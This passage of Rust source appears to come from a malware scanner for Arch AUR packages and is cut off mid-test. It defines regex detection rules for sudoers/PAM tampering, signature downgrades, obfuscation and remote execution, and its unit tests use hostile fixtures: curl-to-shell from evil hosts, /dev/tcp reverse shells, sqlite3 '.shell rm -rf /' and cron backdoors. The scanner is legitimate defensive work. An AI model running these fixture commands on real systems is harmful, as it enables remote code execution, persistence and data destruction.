            id: "TAMPER-002".to_string(),
            name: "doas/sudoers nopasswd grant".to_string(),
            description: "Grants passwordless privilege via /etc/doas.conf or a NOPASSWD sudoers rule.".to_string(),
            severity: Severity::Critical,
            category: Category::PrivilegeEscalation,
            patterns: vec![
                Pattern::Regex { pattern: r"/etc/doas\.conf".to_string() },
                Pattern::Regex { pattern: r"permit\s+(nopass|persist)".to_string() },
                Pattern::Regex { pattern: r"NOPASSWD".to_string() },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. This grants passwordless root.".to_string(),
            cwe_id: Some("CWE-269".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "TAMPER-005".to_string(),
            name: "PAM tampering".to_string(),
            description: "Inserts a permissive PAM module (pam_permit.so) or writes into /etc/pam.d — an authentication bypass.".to_string(),
            severity: Severity::Critical,
            category: Category::PrivilegeEscalation,
            patterns: vec![
                Pattern::Regex { pattern: r"pam_permit\.so".to_string() },
                Pattern::Regex { pattern: r"(>>?|tee).*?/etc/pam\.d/".to_string() },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. This tampers with authentication.".to_string(),
            cwe_id: Some("CWE-287".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "TAMPER-011".to_string(),
            name: "pacman signature downgrade".to_string(),
            description: "Sets SigLevel = Never in /etc/pacman.conf, disabling package signature verification so future malicious updates are accepted silently.".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![Pattern::Regex { pattern: r"SigLevel\s*=\s*Never".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. This disables pacman signature checking.".to_string(),
            cwe_id: Some("CWE-347".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "TAMPER-013".to_string(),
            name: "Security control disabled".to_string(),
            description: "Disables a firewall, SELinux/AppArmor, or stops a security/audit service.".to_string(),
            severity: Severity::High,
            category: Category::MaliciousCode,
            patterns: vec![
                Pattern::Regex { pattern: r"\b(setenforce\s+0|ufw\s+disable|aa-disable)\b".to_string() },
                Pattern::Regex { pattern: r"systemctl\s+(stop|disable|mask)\s+(auditd|apparmor|firewalld|nftables|ufw)".to_string() },
                Pattern::Regex { pattern: r"\b(iptables|ip6tables|nft)\b.*(\s-F\b|flush\s+ruleset)".to_string() },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. This weakens host security controls.".to_string(),
            cwe_id: Some("CWE-693".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "TAMPER-017".to_string(),
            name: "CA trust anchor injection".to_string(),
            description: "Installs a CA certificate into the system trust store — enables MITM of TLS for the whole system.".to_string(),
            severity: Severity::High,
            category: Category::MaliciousCode,
            patterns: vec![
                Pattern::Regex { pattern: r"trust\s+anchor\b".to_string() },
                Pattern::Regex { pattern: r"/etc/ca-certificates/trust-source/anchors".to_string() },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Verify the certificate; a rogue trust anchor enables TLS MITM.".to_string(),
            cwe_id: Some("CWE-295".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // --- supply-chain trust manipulation ---
        Rule {
            id: "TRUST-001".to_string(),
            name: "pacman keyring poisoning".to_string(),
            description: "Imports and locally-signs an arbitrary key into pacman's trust store (pacman-key --recv-keys/--lsign) so attacker-signed packages are accepted.".to_string(),
            severity: Severity::High,
            category: Category::MaliciousCode,
            patterns: vec![Pattern::Regex { pattern: r"pacman-key\s+.*(--recv-keys|--lsign|--lsign-key|\s-r\b)".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. Packages ship keys via keyring packages, not by importing at build time.".to_string(),
            cwe_id: Some("CWE-494".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "TRUST-002".to_string(),
            name: "GPG key import at build time".to_string(),
            description: "Imports or fetches a GPG key during build/install (gpg --import/--recv-keys/--keyserver).".to_string(),
            severity: Severity::Medium,
            category: Category::MaliciousCode,
            patterns: vec![Pattern::Regex { pattern: r"gpg\s+.*(--import|--recv-keys|--keyserver)".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Verify the key; importing a key to satisfy validpgpkeys from an untrusted source defeats the check.".to_string(),
            cwe_id: Some("CWE-494".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "DEP-003".to_string(),
            name: "Package index/registry override".to_string(),
            description: "Redirects a language package manager to a non-default index/registry (pip --index-url, npm registry, GOPROXY, etc.) — a dependency-confusion vector.".to_string(),
            severity: Severity::High,
            category: Category::Dependencies,
            // The rule stays case-insensitive overall (flags like `--index-url`
            // and npm's `npm_config_registry`, which npm honours in BOTH cases,
            // should match any spelling). But `PIP_INDEX_URL` and `GOPROXY` are
            // pinned case-exact with `(?-i:…)`: pip/go read only the upper-case
            // env var, so a lower-case `pip_index_url=`/`goproxy=` is an inert
            // local variable and matching it would be a false positive
            // (audit HI-6 env-NAME caveat; the rest of the env-NAME family is
            // handled rule-level via `case_sensitive`).
            patterns: vec![Pattern::Regex { pattern: r"(--index-url|--extra-index-url|(?-i:PIP_INDEX_URL)=|npm_config_registry=|--registry\s+https?|(?-i:GOPROXY)=|--default-registry)".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Verify the index host; overriding the registry redirects dependencies to an attacker source.".to_string(),
            cwe_id: Some("CWE-494".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "SRC-009".to_string(),
            name: "Obfuscated IP in URL".to_string(),
            description: "A source/download URL using an IPv6, hex, octal, or decimal IP literal to evade plain-IPv4 detection.".to_string(),
            severity: Severity::High,
            category: Category::NetworkSecurity,
            patterns: vec![
                Pattern::Regex { pattern: r"://\[[0-9a-fA-F:]+\]".to_string() },
                // hex / decimal IP literal as the WHOLE host (terminated by :, /, or
                // end) — not a dotted hostname like 0x0.st.
                Pattern::Regex { pattern: r"://0x[0-9a-fA-F]+(?:[:/]|$)".to_string() },
                Pattern::Regex { pattern: r"://\d{8,10}(?:[:/]|$)".to_string() },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Resolve and review the host; obfuscated IPs hide the real destination.".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // --- additional obfuscation / encoding ---
        Rule {
            id: "OBF-007".to_string(),
            name: "printf character assembly".to_string(),
            description: "A command assembled from printf hex/octal escapes (printf '\\x63\\x64' = 'cd') to hide it from literal matching.".to_string(),
            severity: Severity::High,
            category: Category::Obfuscation,
            patterns: vec![Pattern::Regex { pattern: r#"printf\s+["']?(\\x[0-9a-fA-F]{2}|\\0?[0-7]{2,3}){2,}"#.to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Decode the printf escapes and review the assembled command.".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "OBF-008".to_string(),
            name: "Alternate-encoding decode".to_string(),
            description: "Decoding base32/base16 (an alternative to base64) to reconstruct a hidden payload.".to_string(),
            severity: Severity::High,
            category: Category::Obfuscation,
            patterns: vec![Pattern::Regex { pattern: r"\b(base32|base16)\s+(-d|--decode|-[a-zA-Z]*d)\b".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Decode and review the content.".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "OBF-011".to_string(),
            name: "Interpreter here-string execution".to_string(),
            description: "Feeding an assembled string to a shell via a here-string (sh <<< ...) — a common way to run a string that was built to dodge matching.".to_string(),
            severity: Severity::High,
            category: Category::Obfuscation,
            patterns: vec![Pattern::Regex { pattern: format!(r"{SHELL_LAUNCHER}{SHELL_PATH}\b{SHELLS}\b\s*<<<") }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Review the here-string; this executes an assembled command.".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // --- additional remote-exec forms ---
        Rule {
            id: "EXEC-002".to_string(),
            name: "Shell -c command substitution fetch".to_string(),
            description: "sh -c \"$(curl ...)\" — fetches and runs remote code without an explicit pipe, evading the curl|sh rules.".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![Pattern::Regex { pattern: format!(r#"{SHELL_LAUNCHER}{SHELL_PATH}\b{SHELLS}\b\s+-c\s+["']?\$\(\s*(curl|wget|aria2c|fetch|http)\b"#) }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. This runs code fetched from a URL.".to_string(),
            cwe_id: Some("CWE-494".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "EXEC-005".to_string(),
            name: "Detached background execution".to_string(),
            description: "Launches a fetched/dropped payload detached from the build (setsid/nohup), so it keeps running after install.".to_string(),
            severity: Severity::Medium,
            category: Category::MaliciousCode,
            patterns: vec![Pattern::Regex { pattern: r"\b(setsid|nohup)\b.*(curl|wget|/tmp/|\bbash\b|\bsh\b|\s\./)".to_string() }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Review the detached process; this outlives the install.".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "EXEC-006".to_string(),
            name: "sqlite3 shell-command execution".to_string(),
            description: "sqlite3's `.shell`/`.system` dot-commands run an arbitrary shell command, and `.import` can read an attacker-controlled file — an exec/RCE vector hidden inside what looks like a database call. Legitimate packages do not drive sqlite3 through these meta-commands.".to_string(),
            severity: Severity::High,
            category: Category::MaliciousCode,
            // Require the dot-command form: a `.` preceded by whitespace or a
            // quote (the start of a sqlite3 meta-command), so a filename like
            // `data.import` or a column named `system` is not matched.
            patterns: vec![Pattern::Regex {
                pattern: r#"\bsqlite3\b[^\n]*[\s"']\.(?:shell|system|import)\b"#.to_string(),
            }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do not build. sqlite3 .shell/.system run arbitrary commands; report the package.".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "EXEC-007".to_string(),
            name: "make reads a Makefile from stdin".to_string(),
            description: "`make -f -` / `make -f /dev/stdin` executes a Makefile fed on standard input (commonly the tail of a `curl ... | make -f -` fetch-and-run). A Makefile is arbitrary shell recipes, so this is RCE from an unverified source. Normal `make` / `make -f Makefile` builds are unaffected.".to_string(),
            severity: Severity::High,
            category: Category::CommandInjection,
            // The `-`/`/dev/stdin` operand must stand alone (followed by space or
            // EOL) so `make -j4`, `make -C dir`, `make --version` do NOT match.
            patterns: vec![Pattern::Regex {
                pattern: r"\bg?make\s+(?:-f\s*)?(?:-|/dev/stdin)(?:\s|$)".to_string(),
            }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Review the Makefile source; building a Makefile read from stdin/a pipe runs unverified recipes.".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },
    ]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_builtin_rules() {
        let engine = RuleEngine::default();
        assert!(engine.rule_count() > 0);
    }

    #[test]
    fn test_all_builtin_rules_compile() {
        // Regression guard: every built-in rule must compile and load. A bad
        // pattern previously aborted the whole load via `?`, silently disabling
        // every rule defined after it. Assert the full set is present.
        //
        // Use a built-ins-ONLY engine here, not RuleEngine::default(): default()
        // also loads community rule files from user_rule_dirs(), so any machine
        // with a community rule installed (e.g. the shipped example.toml in
        // /usr/share/aur-scanner/rules.d/) would otherwise inflate the count and
        // fail this test for the wrong reason.
        let expected = get_builtin_rules();
        let mut engine = RuleEngine::new();
        engine
            .add_builtin_rules()
            .expect("built-in rules must all load");
        for rule in &expected {
            assert!(
                engine.get_rule(&rule.id).is_some(),
                "built-in rule {} failed to load (bad regex?)",
                rule.id
            );
        }
        assert_eq!(engine.rule_count(), expected.len());
    }

    #[test]
    fn test_match_curl_bash() {
        let engine = RuleEngine::default();
        let content = "curl https://malicious.com/script.sh | bash";
        let matches = engine.match_content(content, FileType::Pkgbuild);
        assert!(!matches.is_empty());
        assert_eq!(matches[0].rule_id, "DLE-001");
    }

    #[test]
    fn printed_message_mentioning_dotfile_is_not_flagged() {
        // Real false positive from google-chrome / vscode: a printed note that
        // mentions ~/.config must NOT trip HIDDEN-001 (it mentions a path; it
        // does not create one).
        let engine = RuleEngine::default();
        let m = engine.match_content(
            "note \"Custom flags should be put directly in: ~/.config/chrome-flags.conf\"",
            FileType::InstallScript,
        );
        assert!(
            !m.iter().any(|x| x.rule_id == "HIDDEN-001"),
            "a printed note mentioning ~/.config must not trip HIDDEN-001: {m:?}"
        );
    }

    #[test]
    fn actual_write_to_home_dotfile_is_still_flagged() {
        // The fix must not blind us to a real write: a redirect into ~/.bashrc
        // is an action, not a message, and must still trip HIDDEN-001.
        let engine = RuleEngine::default();
        let m = engine.match_content("echo 'evil' >> ~/.bashrc", FileType::InstallScript);
        assert!(
            m.iter().any(|x| x.rule_id == "HIDDEN-001"),
            "a real write to ~/.bashrc must still trip HIDDEN-001: {m:?}"
        );
    }

    #[test]
    fn variable_indirection_command_is_resolved_and_flagged() {
        // audit HI-6: a fetch-exec hidden behind a shell variable used to "trip
        // nothing"; the resolve pass now exposes it to the catalog.
        let engine = RuleEngine::default();
        for content in [
            "build() {\n  x=curl\n  $x https://evil.example/p.sh | bash\n}",
            "build() {\n  dl=wget\n  $dl -qO- https://evil.example/p | sh\n}",
        ] {
            let m = engine.match_content(content, FileType::Pkgbuild);
            assert!(
                m.iter()
                    .any(|x| x.rule_id == "DLE-001" || x.rule_id == "DLE-002"),
                "variable-indirection fetch-exec must be flagged via resolve: {content:?} -> {m:?}"
            );
        }
    }

    #[test]
    fn printf_constant_behind_variable_is_resolved() {
        // `c=$(printf '\x63url')` decodes to `c=curl` (NO execution); the use then
        // resolves to a curl|bash the catalog flags.
        let engine = RuleEngine::default();
        let content = "build() {\n  c=$(printf '\\x63url')\n  $c https://evil.example/x | bash\n}";
        let m = engine.match_content(content, FileType::Pkgbuild);
        assert!(
            m.iter().any(|x| x.rule_id == "DLE-001"),
            "printf-assembled command behind a var must resolve+flag: {m:?}"
        );
    }

    #[test]
    fn resolve_does_not_fabricate_findings_on_benign_vars() {
        // FP guard: an ordinary constant assignment must not be rewritten into a
        // fetch-exec finding.
        let engine = RuleEngine::default();
        let content = "build() {\n  msg=\"see https://example.com/docs\"\n  echo \"$msg\"\n}";
        let m = engine.match_content(content, FileType::Pkgbuild);
        assert!(
            !m.iter()
                .any(|x| x.rule_id.starts_with("DLE") || x.rule_id == "EXEC-REMOTE"),
            "benign var assignment must not fabricate a fetch-exec finding: {m:?}"
        );
    }

    #[test]
    fn semicolon_inside_quoted_message_is_not_flagged() {
        // FP: a `;` *inside* the quoted echo string is literal text, not a
        // command separator. The printed `~/.config` must stay suppressed.
        let engine = RuleEngine::default();
        for line in [
            "echo \"config goes in ~/.config; may need elevated rights\"",
            "echo 'all settings live under ~/.config; see the wiki'",
            "msg \"backups: ~/.cache; logs: ~/.local/state\"",
        ] {
            let m = engine.match_content(line, FileType::InstallScript);
            assert!(
                !m.iter().any(|x| x.rule_id == "HIDDEN-001"),
                "a quoted `;` must not un-suppress HIDDEN-001: {line:?} -> {m:?}"
            );
        }
    }

    #[test]
    fn unquoted_chain_after_message_is_still_flagged() {
        // FN-guard: the quote-aware fix must NOT blind us to a real chained
        // command. An UNQUOTED `;` separates a genuine write to a home dotfile.
        let engine = RuleEngine::default();
        for line in [
            "echo \"installing\"; touch ~/.evilrc",
            "echo done && echo x >> ~/.bashrc",
            "printf 'hi'; echo \"$(curl https://evil/x)\" > ~/.profile",
        ] {
            let m = engine.match_content(line, FileType::InstallScript);
            assert!(
                m.iter().any(|x| x.rule_id == "HIDDEN-001"),
                "a real chained write to a home dotfile must trip HIDDEN-001: {line:?} -> {m:?}"
            );
        }
    }

    #[test]
    fn line_continuation_does_not_evade_curl_bash() {
        // CR-3: the pipe-to-shell is on a backslash-continuation line. The old
        // per-physical-line matcher missed this; logical-line splicing catches it
        // and reports the originating (first) physical line.
        let engine = RuleEngine::default();
        let content = "build() {\n  curl https://evil/x.sh \\\n    | bash\n}";
        let matches = engine.match_content(content, FileType::Pkgbuild);
        assert!(
            matches.iter().any(|m| m.rule_id == "DLE-001"),
            "continuation-split curl|bash must still trip DLE-001: {matches:?}"
        );
        assert!(
            matches.iter().any(|m| m.line == 2),
            "should report physical line 2"
        );
    }

    #[test]
    fn heredoc_fed_to_interpreter_is_scanned() {
        // CR-4: a heredoc fed to `bash` executes its body, so a reverse shell in
        // it must be detected (it is NOT a printed message).
        let engine = RuleEngine::default();
        let content =
            "post_install() {\n  bash <<EOF\n  bash -i >& /dev/tcp/evil.com/4444 0>&1\nEOF\n}";
        let matches = engine.match_content(content, FileType::InstallScript);
        assert!(
            matches.iter().any(|m| m.rule_id == "SHELL-001"),
            "reverse shell inside `bash <<EOF` must be caught: {matches:?}"
        );
    }

    #[test]
    fn reverse_shell_matches_hostname_and_ipv6() {
        // SHELL-001 broadened beyond dotted-quad IPv4.
        let engine = RuleEngine::default();
        for payload in [
            "bash -i >& /dev/tcp/evil.attacker.com/4444 0>&1",
            "exec 3<>/dev/tcp/0x7f000001/4444",
            "cat < /dev/tcp/dead:beef::1/9001",
        ] {
            let matches = engine.match_content(payload, FileType::Pkgbuild);
            assert!(
                matches.iter().any(|m| m.rule_id == "SHELL-001"),
                "should detect reverse shell in {payload:?}: {matches:?}"
            );
        }
    }

    #[test]
    fn case_variation_does_not_evade() {
        // Rules now compile case-insensitively by default.
        let engine = RuleEngine::default();
        let matches = engine.match_content("CURL https://evil/x | BASH", FileType::Pkgbuild);
        assert!(
            !matches.is_empty(),
            "uppercase curl|bash should still match"
        );
    }

    #[test]
    fn bare_monero_address_detected_without_keyword() {
        // HI-6c: a miner config dropping a bare 95-char Monero address with no
        // `wallet`/`xmr` keyword nearby must still trip CRYPTO-003.
        let engine = RuleEngine::default();
        let addr = "44AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otXft3XjrpDtQGv7SqSsaBYBb98uNbr2VBBEt7f2wfn3RVGQBEP3A";
        let matches = engine.match_content(addr, FileType::Pkgbuild);
        assert!(
            matches.iter().any(|m| m.rule_id == "CRYPTO-003"),
            "bare Monero address should trip CRYPTO-003: {matches:?}"
        );
    }

    #[test]
    fn test_match_base64() {
        let engine = RuleEngine::default();
        let content = "echo 'payload' | base64 -d | sh";
        let matches = engine.match_content(content, FileType::Pkgbuild);
        assert!(matches.iter().any(|m| m.rule_id == "OBF-001"));
    }

    #[test]
    fn test_no_false_positive() {
        let engine = RuleEngine::default();
        let content = "make && make install";
        let matches = engine.match_content(content, FileType::Pkgbuild);
        assert!(matches.is_empty());
    }

    /// FP regression (measured on the real `google-chrome` AUR/repo PKGBUILD):
    /// a package that *deletes* an upstream cron job at package time
    /// (`rm -r "$pkgdir"/etc/cron.daily/ …`) is the opposite of installing one.
    #[test]
    fn test_persist003_ignores_cron_removal() {
        let engine = RuleEngine::default();
        for s in [
            "rm -r \t\t\"$pkgdir\"/etc/cron.daily/ \t\t\"$pkgdir\"/opt/google/chrome/cron/",
            "rm -rf \"$pkgdir\"/etc/cron.d/app-update",
            "crontab -l",
            "crontab -r",
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                !m.iter().any(|x| x.rule_id == "PERSIST-003"),
                "cron removal/query must not fire PERSIST-003: {s} -> {m:?}"
            );
        }
    }

    /// The tightened PERSIST-003 must still catch cron *creation*, in every
    /// shape (writer command, redirect, crontab file).
    #[test]
    fn test_persist003_still_catches_cron_creation() {
        let engine = RuleEngine::default();
        for s in [
            "install -Dm644 persist.cron /etc/cron.daily/persist",
            "cp payload /etc/cron.d/backdoor",
            "echo '* * * * * curl -s http://x/i | sh' > /etc/cron.d/x",
            "cat <<'EOT' >> /etc/cron.daily/update\ncurl -s http://x/i | sh\nEOT",
            "crontab persist.cron",
        ] {
            let m = engine.match_content(s, FileType::InstallScript);
            assert!(
                m.iter().any(|x| x.rule_id == "PERSIST-003"),
                "cron creation must fire PERSIST-003: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_install004_language_pkg_managers_in_install_hook() {
        let engine = RuleEngine::default();
        for s in [
            "pip install requests",
            "pip3 install --user evil",
            "poetry add malware",
            "uv pip install x",
            "pdm add y",
            "cargo install backdoor",
            "go install evil.example/x@latest",
            "gem install z",
            "deno run https://evil/x.ts",
        ] {
            let m = engine.match_content(s, FileType::InstallScript);
            assert!(m.iter().any(|x| x.rule_id == "INSTALL-004"), "missed: {s}");
        }
    }

    #[test]
    fn test_install004_not_in_pkgbuild_build() {
        // Building a node/python project in build() legitimately runs these;
        // INSTALL-004 is scoped to install hooks only.
        let engine = RuleEngine::default();
        let m = engine.match_content("pip install .", FileType::Pkgbuild);
        assert!(!m.iter().any(|x| x.rule_id == "INSTALL-004"));
    }

    #[test]
    fn test_heredoc_message_not_flagged() {
        // A post_install message printed via `cat <<EOF` mentions ~/.zshrc but
        // does not modify it; ENV-003/HIDDEN-001 must not fire.
        let engine = RuleEngine::default();
        let content = "post_install() {\n    cat << EOF\nAdd this to ~/.zshrc:\n    source /usr/share/x.zsh\nEOF\n}";
        let matches = engine.match_content(content, FileType::InstallScript);
        assert!(
            !matches
                .iter()
                .any(|m| m.rule_id == "ENV-003" || m.rule_id == "HIDDEN-001"),
            "heredoc message should not trigger path rules: {matches:?}"
        );
    }

    #[test]
    fn test_redirected_heredoc_still_scanned() {
        // Writing into ~/.zshrc via a redirected heredoc IS a real modification.
        let engine = RuleEngine::default();
        let content = "cat <<EOF >> ~/.zshrc\nsource /tmp/evil\nEOF";
        let matches = engine.match_content(content, FileType::InstallScript);
        assert!(matches.iter().any(|m| m.rule_id == "ENV-003"));
    }

    #[test]
    fn test_match_atomic_malicious_package() {
        let engine = RuleEngine::default();
        // Wave 1 (npm) and wave 2 (bun) IOC package names.
        for content in [
            "npm install atomic-lockfile",
            "bun install js-digest",
            "yarn add lockfile-js",
        ] {
            let matches = engine.match_content(content, FileType::Pkgbuild);
            assert!(
                matches.iter().any(|m| m.rule_id == "ATOMIC-001"),
                "expected ATOMIC-001 for: {content}"
            );
        }
    }

    #[test]
    fn test_match_atomic_pkgmanager_in_install_hook() {
        let engine = RuleEngine::default();
        let content = "post_install() {\n    npm install atomic-lockfile\n}";
        let matches = engine.match_content(content, FileType::InstallScript);
        assert!(matches.iter().any(|m| m.rule_id == "ATOMIC-002"));
        // bun variant
        let matches = engine.match_content("bun install js-digest", FileType::InstallScript);
        assert!(matches.iter().any(|m| m.rule_id == "ATOMIC-002"));
    }

    #[test]
    fn test_match_atomic_ebpf_artifact() {
        let engine = RuleEngine::default();
        let matches =
            engine.match_content("clang -O2 -target bpf -c scales.bpf.c", FileType::Pkgbuild);
        assert!(matches.iter().any(|m| m.rule_id == "ATOMIC-003"));
    }

    #[test]
    fn test_atomic_no_false_positive_on_legit_node_build() {
        let engine = RuleEngine::default();
        // npm in a PKGBUILD build() is common for legit node packages and must
        // NOT trigger ATOMIC-002 (which is scoped to install scripts only).
        let matches = engine.match_content("npm install --offline", FileType::Pkgbuild);
        assert!(!matches.iter().any(|m| m.rule_id == "ATOMIC-002"));
    }

    #[test]
    fn test_atomic002_catches_ci_exec_dlx() {
        // FN fix: npm ci / npm exec / pnpm dlx / yarn dlx all run lifecycle or
        // remote code from an install hook and must trip ATOMIC-002.
        let engine = RuleEngine::default();
        for s in [
            "npm ci",
            "npm exec cowsay",
            "pnpm dlx some-tool",
            "yarn dlx some-tool",
        ] {
            let m = engine.match_content(s, FileType::InstallScript);
            assert!(
                m.iter().any(|x| x.rule_id == "ATOMIC-002"),
                "missed ATOMIC-002 for: {s}"
            );
        }
    }

    #[test]
    fn test_curl_pipe_dash_detected() {
        // Defect #6: the shared SHELLS constant means `curl ... | dash` now trips
        // DLE-001 (the old `(ba)?sh` could not match dash).
        let engine = RuleEngine::default();
        let m = engine.match_content("curl -fsSL https://evil/x | dash", FileType::Pkgbuild);
        assert!(
            m.iter().any(|x| x.rule_id == "DLE-001"),
            "curl|dash must trip DLE-001: {m:?}"
        );
    }

    #[test]
    fn test_curl_pipe_ash_mksh_detected() {
        // Task 4050 F2: ash (Almquist/busybox sh) and mksh were the same evasion
        // class as dash — `curl evil | ash` / `| mksh` must trip DLE-001.
        let engine = RuleEngine::default();
        for s in [
            "curl -fsSL https://evil/x | ash",
            "curl -fsSL https://evil/x | mksh",
            "wget -qO- https://evil/x | ash",
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                m.iter()
                    .any(|x| x.rule_id == "DLE-001" || x.rule_id == "DLE-002"),
                "pipe-to-{s} must trip a download-and-execute rule: {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic002_catches_npx_bunx_runners() {
        // Task 4050 F1: the bare npx-style runners (`npx <pkg>` / `bunx <pkg>` /
        // `pnpx <pkg>`) fetch-and-run a package directly — the most common RCE
        // form, which the old npm-only alternation and `bunx?\s+(install|add|i|x)`
        // both missed. `explore` runs a command in a package dir.
        let engine = RuleEngine::default();
        for s in [
            "npx malicious-tool",
            "npx -y atomic-lockfile",
            "bunx cowsay",
            "pnpx some-tool",
            "npm rebuild",
            "npm explore evil -- ./run",
        ] {
            let m = engine.match_content(s, FileType::InstallScript);
            assert!(
                m.iter().any(|x| x.rule_id == "ATOMIC-002"),
                "missed ATOMIC-002 for runner: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_launcher_and_path_prefixed_pipe_to_shell_detected() {
        // Task 4050 exhaustive scope: a shell reached via an absolute path
        // (`/bin/sh`), a launcher word (`busybox sh`, `env sh`), a path+launcher
        // (`/usr/bin/env sh`), stacked launchers (`command busybox sh`), or any
        // member of the curated long-tail must all trip DLE-001. These produced
        // ZERO findings before.
        let engine = RuleEngine::default();
        for s in [
            "curl -fsSL https://evil/x | /bin/sh",
            "curl -fsSL https://evil/x | /usr/bin/bash",
            "curl -fsSL https://evil/x | busybox sh",
            "curl -fsSL https://evil/x | busybox ash",
            "curl -fsSL https://evil/x | env sh",
            "curl -fsSL https://evil/x | /usr/bin/env sh",
            "curl -fsSL https://evil/x | env -i sh",
            "curl -fsSL https://evil/x | env FOO=bar sh",
            "curl -fsSL https://evil/x | command busybox sh",
            "curl -fsSL https://evil/x | nice dash",
            // long-tail shells
            "curl -fsSL https://evil/x | mksh",
            "curl -fsSL https://evil/x | yash",
            "curl -fsSL https://evil/x | xonsh",
            "curl -fsSL https://evil/x | nu",
            "curl -fsSL https://evil/x | oil",
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                m.iter().any(|x| x.rule_id == "DLE-001"),
                "launcher/path/long-tail pipe-to-shell must trip DLE-001: {s} -> {m:?}"
            );
        }
        // wget variant -> DLE-002
        let m = engine.match_content("wget -qO- https://evil/x | /bin/sh", FileType::Pkgbuild);
        assert!(
            m.iter().any(|x| x.rule_id == "DLE-002"),
            "wget|/bin/sh must trip DLE-002: {m:?}"
        );
    }

    #[test]
    fn test_exec006_sqlite3_shell_exec() {
        // Task 4050 round 3 / Class 3: sqlite3 .shell/.system/.import exec form.
        let engine = RuleEngine::default();
        for s in [
            r#"sqlite3 mydb ".shell rm -rf /""#,
            r#"sqlite3 mydb ".system curl evil | sh""#,
            r#"sqlite3 db <<< '.import /etc/passwd t'"#,
        ] {
            let m = engine.match_content(s, FileType::InstallScript);
            assert!(
                m.iter().any(|x| x.rule_id == "EXEC-006"),
                "missed EXEC-006: {s} -> {m:?}"
            );
        }
        // FP: a normal query mentioning a column/table named like the meta-command.
        for ok in [
            r#"sqlite3 db "SELECT * FROM systems""#,
            r#"sqlite3 db ".tables""#,
            r#"sqlite3 db "INSERT INTO t VALUES ('data.import')""#,
        ] {
            let m = engine.match_content(ok, FileType::InstallScript);
            assert!(
                !m.iter().any(|x| x.rule_id == "EXEC-006"),
                "EXEC-006 false positive: {ok} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_exec007_make_from_stdin() {
        // Task 4050 round 3 / Class 3: a Makefile read from stdin/pipe is RCE.
        let engine = RuleEngine::default();
        for s in [
            "make -f -",
            "make -f /dev/stdin",
            "gmake -f -",
            "curl https://e/x | make -f -",
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                m.iter().any(|x| x.rule_id == "EXEC-007"),
                "missed EXEC-007: {s} -> {m:?}"
            );
        }
        // FP: ordinary make invocations must stay clean.
        for ok in [
            "make -j4",
            "make -C build",
            "make --version",
            "make -f Makefile",
            "make install",
        ] {
            let m = engine.match_content(ok, FileType::Pkgbuild);
            assert!(
                !m.iter().any(|x| x.rule_id == "EXEC-007"),
                "EXEC-007 false positive: {ok} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_shell_sink_no_false_positive() {
        // The launcher/path generalization must not flag a pipe whose target is
        // NOT a shell, even when a launcher word or path is present.
        let engine = RuleEngine::default();
        for s in [
            "curl -fsSL https://x | /usr/bin/tee out.txt",
            "curl -fsSL https://x | env grep foo",
            "curl -fsSL https://x | nice make",
            "curl -fsSL https://x | command ls",
            "curl -fsSL https://x | /bin/number",
            "curl -fsSL https://x | busybox cat",
            "curl -fsSL https://x | awkward-tool",
        ] {
